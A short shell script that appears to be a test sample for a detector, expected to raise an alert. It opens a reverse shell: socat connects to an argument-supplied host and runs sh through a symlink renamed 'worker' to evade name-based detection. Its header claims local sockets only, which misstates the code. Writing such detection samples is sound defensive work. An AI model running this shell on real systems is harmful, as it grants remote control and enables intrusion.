#!/bin/sh
# @file socat-symlinked-shell.sh
# @brief Socat starts sh through a symbolic link that has another name, on a pair of local sockets, and carries the bytes itself.
# @author Santiago Caicedo
#
# source: socat-exec with the shell reached through a link of another name, written for this corpus
# mode: reverse-tcp
# needs: socat ln
# expect: alert
# rule: R2
# severity: high

d=$(mktemp -d) || exit 1
ln -s "$(command -v sh)" "$d/worker" || exit 1
socat "TCP:$1:$2" EXEC:"$d/worker -i"
rm -rf "$d"
